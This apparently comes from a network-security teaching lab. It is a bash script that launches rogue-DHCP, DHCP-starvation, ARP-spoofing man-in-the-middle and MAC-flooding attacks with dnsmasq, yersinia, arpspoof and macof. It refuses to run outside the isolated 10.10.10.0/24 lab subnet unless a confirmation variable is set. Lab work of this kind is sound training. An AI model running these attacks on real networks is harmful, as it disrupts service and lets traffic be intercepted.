#!/usr/bin/env bash
# LAN attack simulations for Lab 02-06 - run ONLY on KALI1 inside the isolated lab (10.10.10.0/24).
# Requires: dnsmasq, dsniff (arpspoof, macof), yersinia.   Usage: sudo LAB_ATTACK_CONFIRM=yes ./lan-attacks.sh <attack>
#   rogue-dhcp   offer addresses with KALI1 (10.10.10.66) as gateway and DNS        (Ctrl+C to stop)
#   starve       DHCP starvation: DISCOVERs from random MAC addresses               (Ctrl+C to stop)
#   arp-mitm     poison PC1 <-> R1 so their traffic passes through KALI1             (Ctrl+C to stop)
#   macflood     fill the switch CAM table with random source MACs (20000 frames)
set -euo pipefail
attack="${1:?rogue-dhcp|starve|arp-mitm|macflood}"
ifc="${LAB_IFACE:-eth0}"
victim="${LAB_VICTIM:-10.10.10.21}"
gateway="${LAB_GATEWAY:-10.10.10.1}"

[[ "${LAB_ATTACK_CONFIRM:-}" == "yes" ]] || { echo "Refusing: set LAB_ATTACK_CONFIRM=yes (own isolated lab only)."; exit 2; }
myip="$(ip -4 -o addr show dev "${ifc}" | awk '{print $4}' | cut -d/ -f1 | head -1)"
case "${myip}" in
  10.10.10.*) ;;
  *) echo "Refusing: ${ifc} address '${myip}' is not in the lab subnet 10.10.10.0/24."; exit 2 ;;
esac

case "${attack}" in
  rogue-dhcp)
    exec dnsmasq --no-daemon --port=0 --interface="${ifc}" --bind-interfaces \
      --dhcp-range=10.10.10.200,10.10.10.220,10m --dhcp-option=3,"${myip}" --dhcp-option=6,"${myip}" --log-dhcp ;;
  starve)
    exec yersinia dhcp -attack 1 -interface "${ifc}" ;;
  arp-mitm)
    sysctl -q -w net.ipv4.ip_forward=1
    arpspoof -i "${ifc}" -t "${victim}" -r "${gateway}" ;;
  macflood)
    macof -i "${ifc}" -n 20000 ;;
  *) echo "unknown attack ${attack}"; exit 2 ;;
esac
